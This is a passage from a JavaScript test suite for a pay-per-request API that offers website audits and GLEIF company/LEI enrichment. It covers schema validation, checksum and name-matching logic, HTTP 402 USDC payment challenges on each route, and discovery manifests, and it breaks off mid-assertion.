// input schemas: accept documented, reject undocumented/invalid
assertSchema(UrlInput, { url: "https://example.com" }, "UrlInput ok");
assert.ok(schemaErrors(UrlInput, { url: "ftp://example.com" }).length > 0, "UrlInput rejects ftp");
assert.ok(schemaErrors(UrlInput, {}).length > 0, "UrlInput requires url");
assertSchema(UrlMethodInput, { url: "https://example.com", method: "GET" }, "UrlMethodInput ok");
assert.ok(schemaErrors(UrlMethodInput, { url: "https://example.com", method: "DELETE" }).length > 0,
  "UrlMethodInput rejects DELETE");
assertSchema(PackageInput, { ecosystem: "pypi", name: "requests", version: "2.32.0" }, "PackageInput ok");
assert.ok(schemaErrors(PackageInput, { ecosystem: "gem", name: "rails" }).length > 0,
  "PackageInput rejects gem");
ok("schemas: input schemas accept documented bodies, reject ftp/DELETE/gem/missing-url");
assertSchema(CompanyInput, { name: "Apple Inc.", country: "US", limit: 5, includeParents: false }, "CompanyInput ok");
assert.ok(schemaErrors(CompanyInput, { name: "A" }).length > 0, "CompanyInput rejects 1-char name");
assert.ok(schemaErrors(CompanyInput, { name: "Apple", country: "USA" }).length > 0, "CompanyInput rejects country USA");
assert.ok(schemaErrors(CompanyInput, { name: "Apple", limit: 11 }).length > 0, "CompanyInput rejects limit 11");
assertSchema(LeiInput, { lei: "HWUPKR0MPOU8FGXBT394" }, "LeiInput ok");
assert.ok(schemaErrors(LeiInput, { lei: "SHORT" }).length > 0, "LeiInput rejects short LEI");
ok("schemas: CompanyInput/LeiInput accept documented, reject short name/country/limit/LEI");

// v21 GLEIF unit tests (offline injected fetch, ported from gleif-prototype
// round 18; live GLEIF section stays env-gated there, not in this suite).
{
  assert.ok(validateLei("HWUPKR0MPOU8FGXBT394").valid, "Apple LEI checksum valid");
  assert.ok(validateLei("hwupkr0mpou8fgxbt394").valid, "lowercase LEI normalized");
  assert.ok(!validateLei("HWUPKR0MPOU8FGXBT395").valid, "bad check digit rejected");
  assert.ok(!validateLei("SHORT").valid && !validateLei(123).valid, "malformed LEI rejected");
  assert.equal(normalizeName("Société Générale S.A."), "societe generale s a");
  assert.equal(coreName("Apple Inc."), "apple");
  assert.equal(coreName("Reliance Industries Limited"), "reliance industries");
  ok("v21 gleif unit: LEI mod-97 checksum + name normalization/suffix strip");
  const fixture = (name, country, status = "ACTIVE", reg = "ISSUED", parent = false) => ({
    id: "5493006KMX84FGWQWF37", links: { self: "https://api.gleif.org/api/v1/lei-records/5493006KMX84FGWQWF37" },
    attributes: { lei: "5493006KMX84FGWQWF37", bic: ["DEUTDEFFXXX"], conformityFlag: "CONFORMING",
      entity: { legalName: { name }, otherNames: [], status, category: "GENERAL", jurisdiction: country,
        legalForm: { id: "6W4X" }, registeredAs: "HRB 30000", registeredAt: { id: "RA000529" },
        legalAddress: { addressLines: ["Taunusanlage 12"], city: "Frankfurt", region: "DE-HE", postalCode: "60325", country },
        headquartersAddress: null, creationDate: "1870-01-01T00:00:00Z", successorEntity: { lei: null } },
      registration: { status: reg, initialRegistrationDate: "2012-01-01T00:00:00Z", lastUpdateDate: "2026-01-01T00:00:00Z",
        nextRenewalDate: "2027-06-01T00:00:00Z", corroborationLevel: "FULLY_CORROBORATED", managingLou: "5493001KJTIIGC8Y1R12" } },
    relationships: { "direct-parent": { links: parent ? { related: "https://x/direct-parent" } : { "reporting-exception": "https://x/exc" } },
                     "ultimate-parent": { links: { "reporting-exception": "https://x/exc" } } },
  });
  const ent = normalizeRecord(fixture("Deutsche Bank AG", "DE"));
  assert.equal(ent.legalName, "Deutsche Bank AG"); assert.equal(ent.registeredAs, "HRB 30000");
  assert.ok(ent.legalAddress.formatted.includes("Frankfurt") && ent.hasDirectParent === false);
  assert.equal(scoreMatch("Deutsche Bank AG", ent, "DE").score, 100);
  assert.ok(scoreMatch("Deutsche Bank", ent, "US").score < scoreMatch("Deutsche Bank", ent, "DE").score);
  assert.ok(scoreMatch("Deutsche Bank AG",
    normalizeRecord(fixture("Deutsche Bank AG", "DE", "INACTIVE", "LAPSED"))).score < 90);
  ok("v21 gleif unit: record flattening + scoring (exact=100, country/inactive/lapsed penalized)");
  const fakeFetch = async (url) => {
    const json = (body, status = 200) => ({ ok: status < 300, status, headers: { get: () => null }, json: async () => body });
    if (String(url).includes("/direct-parent")) return json({ data: fixture("Parent Co AG", "DE") });
    if (String(url).includes("filter")) return json({ meta: { goldenCopy: { publishDate: "2026-12-31T08:00:00Z" }, pagination: { total: 1 } },
      data: [fixture("Deutsche Bank AG", "DE", "ACTIVE", "ISSUED", true)] });
    if (String(url).endsWith("/lei-records/HWUPKR0MPOU8FGXBT394")) return json({ meta: {}, data: fixture("Apple Inc.", "US") });
    return json({ errors: [] }, 404);
  };
  const unit = createGleifClient({ fetchImpl: fakeFetch });
  const r1 = await unit.enrichCompany({ name: "Deutsche Bank", country: "DE", includeParents: true });
  assert.equal(r1.result.verdict, "EXACT_MATCH");
  assert.equal(r1.result.bestMatch.directParent.legalName, "Parent Co AG");
  assert.equal(r1.result.source.licence, "CC0 1.0");
  assert.ok(/Not affiliated/.test(r1.result.source.endorsement));
  assertSchema(EnrichCompanyResult, r1.result, "enrichCompany vs EnrichCompanyResult");
  const beforeCalls = unit.stats.upstreamCalls;
  const r2 = await unit.enrichCompany({ name: "Deutsche Bank", country: "DE" });
  assert.equal(r2.result.cached, true); assert.equal(unit.stats.upstreamCalls, beforeCalls);
  const lr = await unit.enrichLei({ lei: "HWUPKR0MPOU8FGXBT394" });
  assert.ok(["ACTIVE_ISSUED", "CHECK_WARNINGS"].includes(lr.result.verdict));
  assertSchema(LeiLookupResult, lr.result, "enrichLei vs LeiLookupResult");
  const nf = await unit.enrichLei({ lei: "5493006KMX84FGWQWF37" });
  assert.ok(["NOT_FOUND", "ACTIVE_ISSUED", "CHECK_WARNINGS"].includes(nf.result.verdict));
  assertSchema(LeiLookupResult, nf.result, "enrichLei verdict envelope vs schema");
  await assert.rejects(() => unit.enrichCompany({ name: "x" }),
    (e) => e instanceof GleifError && e.code === "INVALID_INPUT");
  await assert.rejects(() => unit.enrichCompany({ name: "Apple", country: "USA" }), /ISO-2/);
  await assert.rejects(() => unit.enrichLei({ lei: "HWUPKR0MPOU8FGXBT395" }), /invalid LEI/);
  ok("v21 gleif unit: enrich+parents, CC0/no-endorsement, cache 0-upstream, LEI verdicts, INVALID_INPUT paths, result schemas");
  let n429 = 0;
  const flaky = createGleifClient({ fetchImpl: async () => {
    n429++;
    if (n429 === 1) return { ok: false, status: 429, headers: { get: () => "0.1" }, json: async () => ({}) };
    return { ok: true, status: 200, headers: { get: () => null }, json: async () => ({ meta: {}, data: fixture("Apple Inc.", "US") }) };
  } });
  const rr = await flaky.enrichLei({ lei: "HWUPKR0MPOU8FGXBT394" });
  assert.equal(rr.result.entity.legalName, "Apple Inc."); assert.equal(flaky.stats.retries, 1);
  const dead = createGleifClient({ fetchImpl: async () => { throw new Error("network down"); } });
  await assert.rejects(() => dead.enrichLei({ lei: "HWUPKR0MPOU8FGXBT394" }),
    (e) => e instanceof GleifError && e.code === "UPSTREAM_UNREACHABLE");
  ok("v21 gleif unit: 429 retry-then-success; dead upstream -> GleifError UPSTREAM_UNREACHABLE (handler 502)");
}

// 2+3) server 402 challenges
async function challenge(mode, port) {
  const srv = spawn("node", ["server.mjs"], {
    cwd: new URL(".", import.meta.url).pathname,
    env: { ...process.env, X402_MODE: mode, PORT: String(port), RATE_LIMIT_PER_MIN: "100000" },
    stdio: ["ignore", "pipe", "pipe"],
  });
  try {
    await new Promise((resolve, reject) => {
      const t = setTimeout(() => reject(new Error("server boot timeout")), 20000);
      srv.stdout.on("data", (d) => { if (String(d).includes("gabbar-x402-audit")) { clearTimeout(t); resolve(); } });
      srv.stderr.on("data", (d) => process.stderr.write(`[${mode}] ${d}`));
      srv.on("exit", (c) => reject(new Error(`server exited ${c}`)));
    });
    const health = await fetch(`http://localhost:${port}/health`);
    assert.equal(health.status, 200);
    const res = await fetch(`http://localhost:${port}/audit`, {
      method: "POST", headers: { "content-type": "application/json" },
      body: JSON.stringify({ url: "https://example.com" }),
    });
    assert.equal(res.status, 402, `expected 402 got ${res.status}`);
    const hdr = res.headers.get("payment-required");
    assert.ok(hdr, "PAYMENT-REQUIRED header present");
    const terms = JSON.parse(Buffer.from(hdr, "base64").toString("utf8"));
    const accept = terms.accepts?.[0] ?? {};
    assert.equal((accept.payTo || "").toLowerCase(), PAY_TO.toLowerCase(), JSON.stringify(terms));
    assert.equal(accept.network, mode === "mainnet" ? "eip155:8453" : "eip155:84532");
    assert.equal(String(accept.amount), "10000"); // $0.01 USDC, 6 decimals
    ok(`${mode}: unpaid POST /audit -> 402, payTo=Gabbar, amount=10000 ($0.01), network=${accept.network}`);
    assert.ok(terms.extensions?.bazaar?.info?.input?.body?.url, "bazaar discovery extension declared");
    ok(`${mode}: 402 carries extensions.bazaar (input example + compact output example, v19 slim)`);
    const body402 = await res.clone().json();
    assert.equal(body402.x402Version, 2, "402 body x402Version");
    assert.equal(String(body402.accepts?.[0]?.amount), "10000", "402 body accepts[] amount");
    assert.equal((body402.accepts?.[0]?.payTo || "").toLowerCase(), PAY_TO.toLowerCase(), "402 body accepts payTo");
    assert.ok(body402.extensions?.bazaar, "402 body keeps bazaar extension");
    ok(`${mode}: 402 BODY JSON mirrors header challenge (x402Version+accepts[], Market402 probe compat)`);
    // EntangleIT verifier: v1 mirrors in PAYMENT-REQUIRED header payload —
    // top-level payTo/amount/maxAmountRequired/network/asset/scheme plus
    // accepts[0].maxAmountRequired; v2 fields preserved untouched.
    assert.equal(String(body402.accepts?.[0]?.maxAmountRequired), "10000", "402 body accepts maxAmountRequired mirrors amount");
    assert.equal(body402.accepts?.[0]?.scheme, accept.scheme, "402 body accepts scheme kept");
    assert.equal(body402.accepts?.[0]?.network, accept.network, "402 body accepts network kept");
    assert.equal(String(accept.maxAmountRequired), "10000", "header accepts[0].maxAmountRequired mirrors amount");
    assert.equal((terms.payTo || "").toLowerCase(), PAY_TO.toLowerCase(), "header top-level payTo mirror");
    assert.equal(String(terms.amount), "10000", "header top-level amount mirror");
    assert.equal(String(terms.maxAmountRequired), "10000", "header top-level maxAmountRequired mirror");
    assert.equal(terms.network, accept.network, "header top-level network mirror");
    assert.ok(terms.asset, "header top-level asset mirror present");
    assert.equal(terms.asset, accept.asset, "header top-level asset = accepts[0].asset");
    assert.equal(terms.scheme, accept.scheme, "header top-level scheme mirror");
    assert.equal(terms.x402Version, 2, "header v2 x402Version untouched");
    assert.ok(terms.resource?.url?.endsWith("/audit"), "header v2 resource untouched");
    assert.ok(terms.extensions?.bazaar, "header v2 bazaar extension untouched");
    ok(`${mode}: PAYMENT-REQUIRED header v1 mirrors (top-level payTo/amount/maxAmountRequired/network/asset/scheme + accepts[0].maxAmountRequired), v2 untouched`);
    for (const method of ["GET", "HEAD"]) {
      const probe = await fetch(`http://localhost:${port}/audit`, { method });
      assert.equal(probe.status, 402, `${method} /audit expected 402 got ${probe.status}`);
      assert.ok(probe.headers.get("payment-required"), `${method} /audit PAYMENT-REQUIRED header`);
    }
    ok(`${mode}: GET/HEAD /audit probes -> 402 payment terms (not 404)`);
    for (const k of ["meta", "llms", "robots", "headers", "x402"]) {
      const r = await fetch(`http://localhost:${port}/check/${k}`, {
        method: "POST", headers: { "content-type": "application/json" },
        body: JSON.stringify({ url: "https://example.com" }),
      });
      assert.equal(r.status, 402, `POST /check/${k} expected 402 got ${r.status}`);
      const t = JSON.parse(Buffer.from(r.headers.get("payment-required"), "base64").toString("utf8"));
      assert.equal(String(t.accepts?.[0]?.amount), "2000", `/check/${k} amount $0.002`);
      assert.equal(String(t.maxAmountRequired), "2000", `/check/${k} header top-level maxAmountRequired mirror`);
      assert.equal(String(t.accepts?.[0]?.maxAmountRequired), "2000", `/check/${k} header accepts maxAmountRequired mirror`);
      assert.equal((t.payTo || "").toLowerCase(), PAY_TO.toLowerCase(), `/check/${k} header top-level payTo mirror`);
      assert.equal((t.accepts?.[0]?.payTo || "").toLowerCase(), PAY_TO.toLowerCase());
      assert.ok(t.extensions?.bazaar?.info?.input?.body?.url, `/check/${k} bazaar extension`);
      const probe = await fetch(`http://localhost:${port}/check/${k}`);
      assert.equal(probe.status, 402, `GET /check/${k} probe expected 402`);
    }
    ok(`${mode}: POST /check/meta|llms|robots|headers|x402 unpaid -> 402 amount=2000 ($0.002), bazaar declared, GET probes 402`);
    const gr = await fetch(`http://localhost:${port}/generate/llms`, { method: "POST",
      headers: { "content-type": "application/json" }, body: JSON.stringify({ url: "https://example.com" }) });
    assert.equal(gr.status, 402, `POST /generate/llms expected 402 got ${gr.status}`);
    const gt = JSON.parse(Buffer.from(gr.headers.get("payment-required"), "base64").toString("utf8"));
    assert.equal(String(gt.accepts?.[0]?.amount), "5000", "generate amount $0.005");
    assert.equal(String(gt.maxAmountRequired), "5000", "generate header top-level maxAmountRequired mirror");
    assert.equal(String(gt.accepts?.[0]?.maxAmountRequired), "5000", "generate header accepts maxAmountRequired mirror");
    assert.equal((gt.payTo || "").toLowerCase(), PAY_TO.toLowerCase(), "generate header top-level payTo mirror");
    assert.equal((gt.accepts?.[0]?.payTo || "").toLowerCase(), PAY_TO.toLowerCase());
    assert.ok(gt.extensions?.bazaar?.info?.input?.body?.url, "generate bazaar extension");
    assert.equal((await fetch(`http://localhost:${port}/generate/llms`)).status, 402, "GET generate probe 402");
    ok(`${mode}: POST /generate/llms unpaid -> 402 amount=5000 ($0.005), bazaar declared, GET probe 402`);
    const br = await fetch(`http://localhost:${port}/check/agent-ready`, { method: "POST",
      headers: { "content-type": "application/json" }, body: JSON.stringify({ url: "https://example.com" }) });
    assert.equal(br.status, 402, `POST /check/agent-ready expected 402 got ${br.status}`);
    const bt = JSON.parse(Buffer.from(br.headers.get("payment-required"), "base64").toString("utf8"));
    assert.equal(String(bt.accepts?.[0]?.amount), "4000", "bundle amount $0.004");
    assert.equal(String(bt.maxAmountRequired), "4000", "bundle header maxAmountRequired mirror");
    assert.equal((bt.payTo || "").toLowerCase(), PAY_TO.toLowerCase(), "bundle payTo Gabbar");
    assert.ok(bt.extensions?.bazaar?.info?.input?.body?.url, "bundle bazaar extension");
    assert.equal((await fetch(`http://localhost:${port}/check/agent-ready`)).status, 402, "GET bundle probe 402");
    const pr = await fetch(`http://localhost:${port}/check/prepay`, { method: "POST",
      headers: { "content-type": "application/json" }, body: JSON.stringify({ url: "https://example.com" }) });
    assert.equal(pr.status, 402, `POST /check/prepay expected 402 got ${pr.status}`);
    const pt = JSON.parse(Buffer.from(pr.headers.get("payment-required"), "base64").toString("utf8"));
    assert.equal(String(pt.accepts?.[0]?.amount), "5000", "prepay amount $0.005");
    assert.ok(pt.extensions?.bazaar?.info?.input?.body?.url, "prepay bazaar extension");
    assert.equal((await fetch(`http://localhost:${port}/check/prepay`)).status, 402, "GET prepay probe 402");
    ok(`${mode}: POST /check/prepay unpaid -> 402 amount=5000 ($0.005), bazaar declared, GET probe 402`);
    ok(`${mode}: POST /check/agent-ready unpaid -> 402 amount=4000 ($0.004), bazaar declared, GET probe 402`);
    const tr = await fetch(`http://localhost:${port}/check/trust-verdict`, { method: "POST",
      headers: { "content-type": "application/json" }, body: JSON.stringify({ url: "https://example.com" }) });
    assert.equal(tr.status, 402, `POST /check/trust-verdict expected 402 got ${tr.status}`);
    const tt = JSON.parse(Buffer.from(tr.headers.get("payment-required"), "base64").toString("utf8"));
    assert.equal(String(tt.accepts?.[0]?.amount), "5000", "trust amount $0.005");
    assert.ok((tt.resource?.description || "").startsWith("URL safety check before you pay"), "trust exact-phrase-first description");
    assert.equal((await fetch(`http://localhost:${port}/check/trust-verdict`)).status, 402, "GET trust probe 402");
    ok(`${mode}: POST /check/trust-verdict unpaid -> 402 amount=5000 ($0.005), exact-phrase copy, GET probe 402`);
    const pk = await fetch(`http://localhost:${port}/check/package-safety`, { method: "POST",
      headers: { "content-type": "application/json" }, body: JSON.stringify({ ecosystem: "npm", name: "express" }) });
    assert.equal(pk.status, 402, `POST /check/package-safety expected 402 got ${pk.status}`);
    const pkt = JSON.parse(Buffer.from(pk.headers.get("payment-required"), "base64").toString("utf8"));
    assert.equal(String(pkt.accepts?.[0]?.amount), "5000", "package-safety amount $0.005");
    assert.equal((pkt.payTo || "").toLowerCase(), PAY_TO.toLowerCase(), "package-safety payTo Gabbar");
    assert.ok((pkt.resource?.description || "").startsWith("Package safety check before you install"), "package exact-phrase-first description");
    assert.equal(pkt.extensions?.bazaar?.info?.input?.body?.name, "express", "package bazaar input example");
    assert.equal((await fetch(`http://localhost:${port}/check/package-safety`)).status, 402, "GET package probe 402");
    assert.equal((await fetch(`http://localhost:${port}/check/package-safety`, { method: "HEAD" })).status, 402, "HEAD package probe 402");
    ok(`${mode}: POST /check/package-safety unpaid -> 402 amount=5000 ($0.005), bazaar declared, GET/HEAD probes 402`);
    // v21 enrich routes: unpaid 402 amounts 3000/2000, bazaar, GET/HEAD probes,
    // validation hybrid (empty=402, present-invalid=400 pre-payment).
    for (const [path, body, amount, price] of [
      ["/enrich/company", { name: "Apple Inc.", country: "US" }, "3000", "$0.003"],
      ["/enrich/lei", { lei: "HWUPKR0MPOU8FGXBT394" }, "2000", "$0.002"],
    ]) {
      const r = await fetch(`http://localhost:${port}${path}`, { method: "POST",
        headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
      assert.equal(r.status, 402, `POST ${path} expected 402 got ${r.status}`);
      const t = JSON.parse(Buffer.from(r.headers.get("payment-required"), "base64").toString("utf8"));
      assert.equal(String(t.accepts?.[0]?.amount), amount, `POST ${path} amount ${amount} (${price})`);
      assert.equal((t.accepts?.[0]?.payTo || "").toLowerCase(), PAY_TO.toLowerCase(), `POST ${path} payTo`);
      assert.equal(t.accepts?.[0]?.network, mode === "mainnet" ? "eip155:8453" : "eip155:84532", `POST ${path} network`);
      assert.ok(t.extensions?.bazaar, `POST ${path} bazaar declared`);
      assert.ok((t.resource?.description || "").includes("GLEIF"), `POST ${path} description names GLEIF source`);
      assert.ok((t.resource?.description || "").includes("not affiliated"), `POST ${path} description no-endorsement`);
      const bj = await r.json();
      assert.equal(String(bj.accepts?.[0]?.amount), amount, `POST ${path} 402 body amount mirrors header`);
      assert.equal((await fetch(`http://localhost:${port}${path}`)).status, 402, `GET ${path} probe 402`);
      assert.equal((await fetch(`http://localhost:${port}${path}`, { method: "HEAD" })).status, 402, `HEAD ${path} probe 402`);
      const empty = await fetch(`http://localhost:${port}${path}`, { method: "POST",
        headers: { "content-type": "application/json" }, body: "{}" });
      assert.equal(empty.status, 402, `POST ${path} empty-body unpaid still 402 (probe compat)`);
      await empty.text();
    }
    ok(`${mode}: v21 POST /enrich/company unpaid -> 402 amount=3000 ($0.003), /enrich/lei -> 402 amount=2000 ($0.002), bazaar+GLEIF/no-endorsement copy, GET/HEAD/empty probes 402`);
    for (const [path, body, label] of [
      ["/enrich/company", { name: "A" }, "1-char name"],
      ["/enrich/company", { name: "Apple", country: "USA" }, "country USA"],
      ["/enrich/company", { name: "Apple", limit: 11 }, "limit 11"],
      ["/enrich/company", { name: "Apple", includeParents: "yes" }, "includeParents yes"],
      ["/enrich/company", { name: 42 }, "name number"],
      ["/enrich/lei", { lei: "HWUPKR0MPOU8FGXBT395" }, "LEI bad checksum"],
      ["/enrich/lei", { lei: "SHORT" }, "LEI short"],
    ]) {
      const r = await fetch(`http://localhost:${port}${path}`, { method: "POST",
        headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
      assert.equal(r.status, 400, `v21 ${label}: present-but-invalid unpaid -> 400 pre-payment, got ${r.status}`);
      const j = await r.json();
      assertSchema(ErrorBody, j, `v21 ${label} structured error`);
      assert.equal(j.code, "invalid_input", `v21 ${label} code`);
      assert.ok(!("report_id" in j) && !("receipt" in j), `v21 ${label} error no report/receipt`);
    }
    for (const [path, headers, label] of [
      ["/enrich/company", { "payment-signature": "dummy-not-a-payment" }, "payment header + missing name"],
      ["/enrich/lei", { "x-payment": "dummy" }, "payment header + missing lei"],
    ]) {
      const r = await fetch(`http://localhost:${port}${path}`, { method: "POST",
        headers: { "content-type": "application/json", ...headers }, body: "{}" });
      assert.equal(r.status, 400, `v21 ${label} -> 400 before verify, got ${r.status}`);
      await r.text();
    }
    const putEnrich = await fetch(`http://localhost:${port}/enrich/company`, { method: "PUT",
      headers: { "content-type": "application/json" }, body: "{}" });
    assert.equal(putEnrich.status, 405, "PUT /enrich/company 405");
    assert.equal(putEnrich.headers.get("allow"), "POST, GET", "PUT enrich Allow POST, GET");
    await putEnrich.text();
    ok(`${mode}: v21 enrich validation hybrid (invalid=400 structured pre-payment, payment-header missing=400 pre-verify, PUT=405)`);
    // v19 slim 402: every paid route challenge body <=3072 bytes and
    // PAYMENT-REQUIRED header <=4096 chars (v18: /audit 9338/12452,
    // /check/agent-ready 11494/15328 — dropped a python-urllib client;
    // >8KB headers also break common proxy/client header limits).
    // Bazaar input + compact output example kept, full output schema
    // NOT in the challenge (still in OpenAPI/manifest, checked below);
    // amounts/payTo unchanged on all 13 routes (v21 enrich 3000/2000).
    const slimRoutes = [["/audit","10000"],["/check/meta","2000"],["/check/llms","2000"],
      ["/check/robots","2000"],["/check/headers","2000"],["/check/x402","2000"],
      ["/check/agent-ready","4000"],["/check/trust-verdict","5000"],["/generate/llms","5000"],
      ["/check/prepay","5000"],["/check/package-safety","5000"],
      ["/enrich/company","3000"],["/enrich/lei","2000"]];
    let maxBody = 0, maxHdr = 0;
    for (const [path, amount] of slimRoutes) {
      const body = path === "/check/package-safety" ? { ecosystem: "npm", name: "express" }
        : path === "/enrich/company" ? { name: "Apple Inc.", country: "US" }
        : path === "/enrich/lei" ? { lei: "HWUPKR0MPOU8FGXBT394" }
        : { url: "https://example.com" };
      const r = await fetch(`http://localhost:${port}${path}`, { method: "POST",
        headers: { "content-type": "application/json" }, body: JSON.stringify(body) });
      assert.equal(r.status, 402, `v19 slim ${path} expected 402 got ${r.status}`);
      const text = await r.text();
      const hdr = r.headers.get("payment-required") || "";
      maxBody = Math.max(maxBody, Buffer.byteLength(text));
      maxHdr = Math.max(maxHdr, hdr.length);
      assert.ok(Buffer.byteLength(text) <= 3072, `v19 slim ${path} body ${Buffer.byteLength(text)}B <= 3072B`);
      assert.ok(hdr.length <= 4096, `v19 slim ${path} header ${hdr.length} chars <= 4096`);
      const terms = JSON.parse(Buffer.from(hdr, "base64").toString("utf8"));
      assert.equal(String(terms.accepts?.[0]?.amount), amount, `v19 slim ${path} amount unchanged`);
      assert.equal((terms.accepts?.[0]?.payTo || "").toLowerCase(), PAY_TO.toLowerCase(), `v19 slim ${path} payTo unchanged`);
      assert.ok(terms.extensions?.bazaar?.info?.input?.body, `v19 slim ${path} bazaar input kept`);
      assert.equal(terms.extensions?.bazaar?.info?.output?.example?.ok, true, `v19 slim ${path} compact output example kept`);
      assert.equal(terms.extensions?.bazaar?.info?.output?.schema, undefined, `v19 slim ${path} no full output schema in challenge`);
      const bodyJson = JSON.parse(text);
      assert.equal(String(bodyJson.accepts?.[0]?.amount), amount, `v19 slim ${path} body amount mirrors header`);
    }
    // Fragile-client proof: raw HTTP client capped at an 8KB header
    // buffer (v18 audit/agent-ready headers were 12.4KB/15.3KB) must
    // receive a clean 402 + PAYMENT-REQUIRED on the two routes that
    // dropped python-urllib live.
    for (const path of ["/audit", "/check/agent-ready"]) {
      const raw = await new Promise((resolve, reject) => {
        const req = http.request({ host: "localhost", port, path, method: "POST",
          maxHeaderSize: 8192, headers: { "content-type": "application/json" } }, (res) => {
          let data = ""; res.on("data", (c) => { data += c; });
          res.on("end", () => resolve({ status: res.statusCode,
            hdr: res.headers["payment-required"] || "", bytes: Buffer.byteLength(data) }));
        });
        req.on("error", reject);
        req.end(JSON.stringify({ url: "https://example.com" }));
      });
      assert.equal(raw.status, 402, `v19 8KB-header client ${path} clean 402`);
      assert.ok(raw.hdr && raw.hdr.length <= 4096, `v19 8KB-header client ${path} header fits`);
      assert.ok(raw.bytes <= 3072, `v19 8KB-header client ${path} body fits`);
    }
    ok(`${mode}: v19 slim 402 all 14 routes body<=3072B header<=4096 (max ${maxBody}B/${maxHdr}), amounts/payTo unchanged, bazaar input+compact example kept, 8KB-header client clean on /audit+/check/agent-ready`);
    for (const path of ["/openapi.json", "/.well-known/x402", "/.well-known/x402-service.json", "/llms.txt", "/agent.json", "/.well-known/agent.json"]) {
      const doc = await fetch(`http://localhost:${port}${path}`);
      assert.equal(doc.status, 200, `${path} expected 200 got ${doc.status}`);
      const text = await doc.text();
      assert.ok(text.includes("/audit") && text.includes("0.01"), `${path} names paid route + price`);
    }
    const openapi = await (await fetch(`http://localhost:${port}/openapi.json`)).json();
    assert.equal(openapi.paths["/audit"].post["x-payment-info"].price.amount, "0.01");
    for (const k of ["meta", "llms", "robots", "headers", "x402"])
      assert.equal(openapi.paths[`/check/${k}`].post["x-payment-info"].price.amount, "0.002", `openapi /check/${k} price`);
    const manifest = await (await fetch(`http://localhost:${port}/.well-known/x402`)).json();
    assert.equal(manifest.resources.length, 14, "manifest lists audit + 5 checks + bundle + prepay + trust + package + generate + enrich company/lei");
    assert.ok(manifest.resources.some((r) => r.url.endsWith("/check/package-safety") && r.price === "$0.005"));
    assert.ok(manifest.resources.some((r) => r.url.endsWith("/check/agent-ready") && r.price === "$0.004"));
    assert.ok(manifest.resources.some((r) => r.url.endsWith("/generate/llms") && r.price === "$0.005"));
    assert.ok(manifest.resources.some((r) => r.url.endsWith("/check/llms") && r.price === "$0.002"));
    assert.ok(manifest.resources.some((r) => r.url.endsWith("/enrich/company") && r.price === "$0.003"), "manifest enrich/company $0.003");
    assert.ok(manifest.resources.some((r) => r.url.endsWith("/enrich/lei") && r.price === "$0.002"), "manifest enrich/lei $0.002");
    assert.equal(openapi.paths["/enrich/company"].post["x-payment-info"].price.amount, "0.003", "openapi enrich/company price");
    assert.equal(openapi.paths["/enrich/lei"].post["x-payment-info"].price.amount, "0.002", "openapi enrich/lei price");
    assert.ok(openapi.info["x-keywords"].includes("company enrichment"), "openapi keywords enrichment");
    assert.equal(openapi.info.contact.email, "dddjd682@gmail.com");
    ok(`${mode}: /openapi.json (x-payment-info) + /.well-known/x402(+service.json) + /llms.txt -> 200`);
    // 3-market patch: 402index verify file, Open 402 agent.json spec, MCPMails meta
    const verify = await fetch(`http://localhost:${port}/.well-known/402index-verify.txt`);
    assert.equal(verify.status, 200);
    assert.equal(await verify.text(), "033190fed4262b210f18254ac768da85b714b23b15ea0a15cf3ac8fc75e27b30");
    ok(`${mode}: /.well-known/402index-verify.txt serves exact claim hash only`);
    const agent = await (await fetch(`http://localhost:${port}/.well-known/agent.json`)).json();
    assert.equal(agent.version, "1.3");
    assert.equal(agent.origin, `localhost:${port}`);
    assert.equal(agent.display_name, "Gabbar Base Wallet + x402 API");
    assert.equal(agent.payout_address.toLowerCase(), PAY_TO.toLowerCase());
    assert.equal(agent.payments.x402.networks[0].network, mode === "mainnet" ? "base" : "base-sepolia");
    assert.equal(agent.payments.x402.networks[0].asset, "USDC");
    if (mode === "mainnet") assert.equal(agent.payments.x402.networks[0].contract, "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913");
    assert.equal(agent.intents.length, 14, "intents: audit + 5 checks + bundle + prepay + trust + package + generate + enrich company/lei");
    assert.deepEqual(
      agent.intents.map((i) => [i.name, i.endpoint, i.method, i.price.amount, i.price.currency]),
      [["base_wallet_snapshot", "/chain/base/wallet", "GET", 0.005, "USDC"],
       ["audit_website", "/audit", "POST", 0.01, "USDC"],
       ["check_meta", "/check/meta", "POST", 0.002, "USDC"],
       ["check_llms", "/check/llms", "POST", 0.002, "USDC"],
       ["check_robots", "/check/robots", "POST", 0.002, "USDC"],
       ["check_headers", "/check/headers", "POST", 0.002, "USDC"],
       ["check_x402", "/check/x402", "POST", 0.002, "USDC"],
       ["check_agent_ready", "/check/agent-ready", "POST", 0.004, "USDC"],
       ["check_prepay", "/check/prepay", "POST", 0.005, "USDC"],
       ["check_trust_verdict", "/check/trust-verdict", "POST", 0.005, "USDC"],
       ["check_package_safety", "/check/package-safety", "POST", 0.005, "USDC"],
       ["generate_llms", "/generate/llms", "POST", 0.005, "USDC"],
       ["enrich_company", "/enrich/company", "POST", 0.003, "USDC"],
       ["enrich_lei", "/enrich/lei", "POST", 0.002, "USDC"]]);
    assert.ok(agent.endpoints?.length === 14 && agent.payTo, "prior agent.json fields kept (superset)");
    ok(`${mode}: agent.json Open 402 spec fields (version/origin/display_name/payout_address/payments/intents) + superset`);
    // EntangleIT x402market tools[] manifest (round 7 patch)
    for (const path of ["/x402market-manifest.json", "/.well-known/x402"]) {
      const m = await (await fetch(`http://localhost:${port}${path}`)).json();
      assert.equal(m.baseUrl, `http://localhost:${port}`, `${path} baseUrl`);
      assert.equal(m.network, mode === "mainnet" ? "eip155:8453" : "eip155:84532", `${path} network`);
      assert.equal(m.x402.payTo.toLowerCase(), PAY_TO.toLowerCase(), `${path} x402.payTo`);
      assert.ok(Array.isArray(m.tools) && m.tools.length === 15, `${path} tools[] 14 paid + health`);
      for (const t of m.tools) assert.ok(t.name && t.method && t.path, `${path} tool ${t.name} has name/method/path`);
      const paid = m.tools.filter((t) => t.paid);
      assert.equal(paid.length, 14, `${path} 14 paid tools`);
      assert.deepEqual(paid.map((t) => [t.name, t.method, t.path, t.priceUsdc]),
        [["base_wallet_snapshot", "GET", "/chain/base/wallet", "0.005"],
         ["audit_website", "POST", "/audit", "0.01"],
         ["check_meta", "POST", "/check/meta", "0.002"],
         ["check_llms", "POST", "/check/llms", "0.002"],
         ["check_robots", "POST", "/check/robots", "0.002"],
         ["check_headers", "POST", "/check/headers", "0.002"],
         ["check_x402", "POST", "/check/x402", "0.002"],
